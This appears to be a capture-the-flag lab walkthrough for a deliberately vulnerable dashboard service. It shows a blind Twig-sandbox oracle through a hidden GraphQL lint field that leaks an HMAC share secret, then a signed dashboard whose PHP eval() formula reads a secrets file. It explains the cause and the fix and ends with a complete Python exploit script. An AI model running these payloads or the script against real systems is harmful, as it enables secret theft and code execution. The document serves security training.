# Walkthrough: Shared dashboards: a lint oracle to widget formulas (GQL-INS-01)

**Engines:** Twig 3.31.1 (sandboxed) and PHP 8.3 `eval()` (worker `api-ins-dashboards`) · **Account:**
`leo.martins` (analyst) · **API:** GraphQL, `POST http://127.0.0.1:8580/graphql`

The goal is the dashboard service's node token, the contents of `/srv/worker/secrets/node-token` on that service.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | GraphQL | `templateLint(body:) { ok }`, listed only by introspection, renders a caption in Twig's sandbox with strict variables; the tenant's getters are allowed, share secret included | blind |
| 2 | page | **Reports → Shared dashboards** imports a definition signed with HMAC-SHA256 under the share secret as signed | feature |
| 3 | GraphQL | `sharedDashboard(id:)` evaluates a signed dashboard's formulas with PHP `eval()` | expression |

## 1. A caption check that answers one bit (GraphQL, blind)

Sign in as `leo.martins` and copy the API key from **My account**. Compare the schema with the Developers page:
introspection lists `templateLint(body: String!): TemplateLint!` (`{ ok }`), which the page never mentions. Its
description:

> Checks a dashboard widget caption before it is saved: ok is true when the caption renders for a sample widget,
> false when it does not. … Variables: widget.title, widget.value, widget.format, period, tenant.name,
> tenant.currency and tenant.sharing (the workspace's dashboard sharing settings: tenant.sharing.enabled and
> tenant.sharing.linkTtl). A query can check up to 20 captions.

```bash
export KEY=<your key from /account>
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
gql '{"query":"{ title: templateLint(body: \"{{ widget.title }}: {{ widget.value|number_format(1) }}\") { ok } undefined: templateLint(body: \"{{ nosuch }}\") { ok } }"}'
```

```json
{"data":{"title":{"ok":true},"undefined":{"ok":false}}}
```

`number_format` and the `{{ … }}` syntax are Twig's; an undefined name fails, so variables are strict. That turns
the answer into an oracle: `{% if <condition> %}{{ nosuch }}{% endif %}` fails (`ok: false`) exactly when the
condition holds.

```
{% if 1 == 1 %}{{ nosuch }}{% endif %}                                → ok: false   (holds)
{% if 1 == 2 %}{{ nosuch }}{% endif %}                                → ok: true
{% if tenant.sharing.shareSecret is defined %}{{ nosuch }}{% endif %}   → ok: false   (a getter the policy allows)
{% if tenant.sharing.shareSecret|length == 20 %}{{ nosuch }}{% endif %} → ok: false
```

The sharing settings are an object whose getters the sandbox policy allows (`getLinkTtl()`, `isEnabled()`), and
`getShareSecret()` is one of them. Twig's `starts with` tests a prefix, and the 16 hexadecimal candidates of a
position fit in one query as aliases (20 are allowed):

```graphql
{ h0: templateLint(body: "{% if tenant.sharing.shareSecret starts with '80d0' %}{{ nosuch }}{% endif %}") { ok }
  h1: templateLint(body: "{% if tenant.sharing.shareSecret starts with '80d1' %}{{ nosuch }}{% endif %}") { ok }
  …
  hf: templateLint(body: "{% if tenant.sharing.shareSecret starts with '80df' %}{{ nosuch }}{% endif %}") { ok } }
```

Exactly one alias answers `false`. Twenty queries give the 20-character share secret:

```
[1] share secret 80d3ddd01872f15010ef (20 queries of 16 aliased captions, 21.7 s)
```

A 21st caption in one query is refused: *A query can check at most 20 captions.* (`QUERY_TOO_COMPLEX`).

## 2. A signed dashboard (page)

**Reports → Shared dashboards** (analysts) lists the dashboards shared with the workspace and imports new ones: a
name, a definition file (JSON: a title and up to 12 widgets with a title, a formula and a format) and an optional
signature. The help says *A dashboard shared from a NexaFlow workspace comes with a signature: the HMAC-SHA256 of
the definition file, in hexadecimal, keyed with the share secret … Signed dashboards are trusted and keep the
formulas they were built with; unsigned dashboards are calculated with the standard report formulas only.*

Sign the definition exactly as you will send it:

```bash
DEF='{"title": "Collections", "widgets": [{"title": "Overdue share", "formula": "round({overdue_total} / {invoice_total} * 100, 1)", "format": "percent"}, {"title": "Node", "formula": "trim(file_get_contents('"'"'/srv/worker/secrets/node-token'"'"'))", "format": "number"}]}'
printf '%s' "$DEF" | openssl dgst -sha256 -hmac 80d3ddd01872f15010ef
```

Paste the name, the definition and the signature into the form and import:

```
“Collections (finance BI)” imported as dsh_a732e4bd (signed, 2 widgets).
```

## 3. Formulas run as PHP (GraphQL, expression)

```bash
gql '{"query":"{ sharedDashboard(id: \"dsh_a732e4bd\") { id name signed widgets { title format value } } }"}'
```

```json
{"data":{"sharedDashboard":{"id":"dsh_a732e4bd","name":"Collections (finance BI)","signed":true,"widgets":[
 {"title":"Overdue share","format":"percent","value":6.2},
 {"title":"Node","format":"number","value":"c60092398b0b94197e2a1e42401124f3"}]}}}
```

The second widget's value is this reset's node token: the lab is solved.

## 4. Why it works

Two injection points in one service, `services/worker-php/src/Labs/InsSharedDashboards.php` (vulnerable region,
lines 114–156):

- NexaFlow (`services/web/nexaflow/gql/workspace.py`) sends each `templateLint` caption as `template.lint` (at most 20
  a query, `check_document()`). `vulnerableLint()` renders it with strict variables in Twig's sandbox, whose
  `SecurityPolicy` allows every `get*`/`is*` method of the tenant classes, so the share secret's getter is allowed
  too; only `ok` comes back, and that is enough.
- The page (`views/shared_dashboards.py`) stores the definition as `dashboard.import`; the worker marks it signed
  when the HMAC matches. `sharedDashboard(id:)` sends only the id and this month's figures as `dashboard.view`, and
  `vulnerableView()` evaluates a signed dashboard's formulas with `eval('return ' . $expression . ';')`.

The signature was meant to say *this dashboard comes from a workspace we share with*; it became a permission to run
PHP, held by anyone who can read the secret, and a yes/no answer was enough to read it.

## 5. The fix

The secure region (lines 158–174) fixes both steps. Captions render with plain arrays and no allowed methods
(`secureLint()`), so `tenant.sharing.shareSecret` is undefined and every check fails alike; every dashboard's
formulas, signed or not, are evaluated by the report expression language (`secureView()`). With the secret taken
from the vulnerable build (only the mode switched), the signed import is still accepted, but:

```json
{"errors":[{"message":"Widget 'Node': the formula is not valid.","path":["sharedDashboard"],"extensions":{"code":"INVALID_FORMULA"}}],"data":{"sharedDashboard":null}}
```

The built-in *Receivables overview* and ordinary signed or unsigned dashboards show the same figures on both builds.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-INS-01 Shared dashboards: a lint oracle to widget formulas. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. GraphQL  Introspection lists templateLint(body:) { ok }, which the Developers page leaves out. It renders a
            dashboard caption in Twig's sandbox with strict variables and answers only ok. The policy allows every
            getter of the tenant's classes, so tenant.sharing.shareSecret is readable:
            {% if <condition> %}{{ nosuch }}{% endif %} is ok: false exactly when the condition holds. Twig's
            "starts with" tests a prefix, and 16 aliased checks a query (20 allowed) find one hex digit.
2. page     Reports -> Shared dashboards: a definition signed with HMAC-SHA256 under the share secret is imported
            as signed, and signed dashboards keep their formulas.
3. GraphQL  sharedDashboard(id:) calculates a signed dashboard's widgets with eval(): file_get_contents() reads
            the node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
PAGE = "/reports/shared-dashboards"
HEX = "0123456789abcdef"
SECRET_LENGTH = 20
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
SECRET = "tenant.sharing.shareSecret"
FORMULA = f"trim(file_get_contents('{TOKEN_FILE}'))"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def lint(nf: NexaFlow, captions: dict[str, str]) -> dict[str, bool]:
    """Aliased templateLint checks in one query: alias -> ok."""
    query = "{ " + " ".join(f"{alias}: templateLint(body: {json.dumps(body)}) {{ ok }}"
                            for alias, body in captions.items()) + " }"
    doc = nf.graphql(query).json() or {}
    if doc.get("errors") or not doc.get("data"):
        raise Blocked(f"step 1: templateLint failed ({json.dumps(doc)[:300]})")
    return {alias: value["ok"] for alias, value in doc["data"].items()}


def holds(condition: str) -> str:
    """A caption that fails (ok: false) exactly when the condition holds."""
    return "{% if " + condition + " %}{{ nosuch }}{% endif %}"


def step1_share_secret(nf: NexaFlow) -> str:
    doc = nf.graphql('{ __type(name: "Query") { fields { name } } }').json() or {}
    developers = nf.page("/developers")
    hidden = [f["name"] for f in doc["data"]["__type"]["fields"] if f["name"] not in developers]
    print(f"[1] report builder fields the Developers page does not mention: {hidden}")
    calibration = lint(nf, {"title": "{{ widget.title }}: {{ widget.value|number_format(1) }}",
                            "undefined": "{{ nosuch }}", "true": holds("1 == 1"), "false": holds("1 == 2"),
                            "secret": holds(f"{SECRET} is defined"),
                            "length": holds(f"{SECRET}|length == {SECRET_LENGTH}")})
    print(f"    calibration: {calibration}")
    if not (calibration["title"] and not calibration["undefined"] and not calibration["true"] and calibration["false"]):
        raise Blocked("step 1: the caption check does not follow strict variables")
    if calibration["secret"] or calibration["length"]:
        raise Blocked("step 1: the captions cannot read the share secret (tenant.sharing.shareSecret is not defined)")
    found, started = "", time.time()
    for position in range(SECRET_LENGTH):
        answers = lint(nf, {f"h{c}": holds(f"{SECRET} starts with '{found + c}'") for c in HEX})
        hits = [alias[1:] for alias, ok in answers.items() if not ok]
        if len(hits) != 1:
            raise Blocked(f"step 1: position {position + 1} matched {hits!r}")
        found += hits[0]
    if lint(nf, {"confirm": holds(f"{SECRET} == '{found}'")})["confirm"]:
        raise Blocked(f"step 1: the extracted value {found} does not match")
    print(f"[1] share secret {found} ({SECRET_LENGTH} queries of 16 aliased captions, {time.time() - started:.1f} s)")
    return found


def definition() -> str:
    return json.dumps({"title": "Collections", "widgets": [
        {"title": "Overdue share", "formula": "round({overdue_total} / {invoice_total} * 100, 1)", "format": "percent"},
        {"title": "Node", "formula": FORMULA, "format": "number"}]})


def step2_signed_import(nf: NexaFlow, secret: str) -> str:
    text = definition()
    signature = hmac.new(secret.encode(), text.encode(), hashlib.sha256).hexdigest()
    status, page = nf.post_form(PAGE, {"name": "Collections (finance BI)", "definition": text, "signature": signature})
    match = re.search(r"imported as (dsh_[0-9a-f]{8}) \((signed|unsigned)", page)
    if not match or match.group(2) != "signed":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 2: the dashboard was not imported as signed ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[2] Reports → Shared dashboards: {match.group(1)} imported with signature {signature[:16]}… (signed)")
    return match.group(1)


def view(nf: NexaFlow, dashboard_id: str) -> Response:
    return nf.graphql("query D($id: ID!) { sharedDashboard(id: $id) { id name signed widgets { title format value } } }",
                      {"id": dashboard_id})


def step3_node_token(nf: NexaFlow, dashboard_id: str) -> str:
    r = view(nf, dashboard_id)
    doc = r.json() or {}
    dashboard = (doc.get("data") or {}).get("sharedDashboard")
    values = [str(w.get("value")) for w in (dashboard or {}).get("widgets", [])]
    token = next((m.group(0) for m in map(TOKEN_RE.search, values) if m), None)
    if not token:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the dashboard did not return the node token ({error})")
    print(f"[3] sharedDashboard({dashboard_id}): {json.dumps(dashboard)}")
    return token


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    secret = step1_share_secret(nf)
    dashboard_id = step2_signed_import(nf, secret)
    return step3_node_token(nf, dashboard_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the dashboard service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
